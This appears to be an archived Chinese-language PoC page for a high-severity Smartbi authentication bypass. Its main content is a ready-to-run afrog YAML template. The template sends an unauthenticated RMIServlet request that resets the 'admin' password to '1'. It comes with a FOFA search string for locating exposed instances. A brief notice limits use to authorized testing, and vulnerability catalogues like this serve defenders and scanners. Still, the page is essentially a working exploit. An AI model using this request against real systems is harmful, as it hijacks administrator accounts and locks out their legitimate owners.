---
title: 'smartbi-changepassword-bypass: Smartbi修改用户密码'
cve: ''
severity: 高危
type: ''
vendor: smartbi
product: Smartbi
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/smartbi-changepassword-bypass.yaml
biupoc_url: https://poc.biu.life/ti/EhbKKRdUtXEoGEfyXuBO67zR4OJvvgU6c4Fi5m4NuhQWnYLtY-2Nur9VGVQLgQsLmaGcRCX3mw-YMJOZ7-0rDD5IanszQzGRRx--
references:
- https://www.cnblogs.com/hetianlab/p/17631904.html
- https://github.com/DarkZ8854/ppp2/blob/main/wpoc/Smartbi/Smartbi%E4%BF%AE%E6%94%B9%E7%94%A8%E6%88%B7%E5%AF%86%E7%A0%81%E6%BC%8F%E6%B4%9E.md
- https://wxb.fzu.edu.cn/info/1015/1891.htm
- https://github.com/Threekiii/Awesome-POC
- https://www.smartbi.com.cn/patchinfo
---

# smartbi-changepassword-bypass: Smartbi修改用户密码

> 数据来源：[BiuPoC](https://poc.biu.life/ti/EhbKKRdUtXEoGEfyXuBO67zR4OJvvgU6c4Fi5m4NuhQWnYLtY-2Nur9VGVQLgQsLmaGcRCX3mw-YMJOZ7-0rDD5IanszQzGRRx--) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Smartbi
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Smartbi修改用户密码漏洞fofa: title="Smartbi"

## PoC

```yaml
id: smartbi-changepassword-bypass

info:
  name: Smartbi修改用户密码
  author: zan8in
  severity: high
  verified: false
  description: |-
    Smartbi修改用户密码漏洞
    fofa: title="Smartbi"
  tags: smartbi,bypass
  created: 2024/11/14

rules:
  r0:
    request:
      method: POST
      path: /smartbi/vision/RMIServlet
      body: |
        className=UserService&methodName=changePasswordEx&params=["admin","","1"]
    expression: response.status == 200 && response.body.bcontains(b'"retCode":0') && response.body.bcontains(b'"duration":')
  r1:
    request:
      method: GET
      path: /smartbi/vision/index.jsp
    expression: response.status == 200 && response.body.bcontains(b'重置密码')
expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_smartbi-changepassword-bypass-smartbi修改用户密码.yaml`](../../pocs/2025/2025_smartbi-changepassword-bypass-smartbi修改用户密码.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/smartbi-changepassword-bypass.yaml
- https://www.cnblogs.com/hetianlab/p/17631904.html
- https://github.com/DarkZ8854/ppp2/blob/main/wpoc/Smartbi/Smartbi%E4%BF%AE%E6%94%B9%E7%94%A8%E6%88%B7%E5%AF%86%E7%A0%81%E6%BC%8F%E6%B4%9E.md
- https://wxb.fzu.edu.cn/info/1015/1891.htm
- https://github.com/Threekiii/Awesome-POC
- https://www.smartbi.com.cn/patchinfo
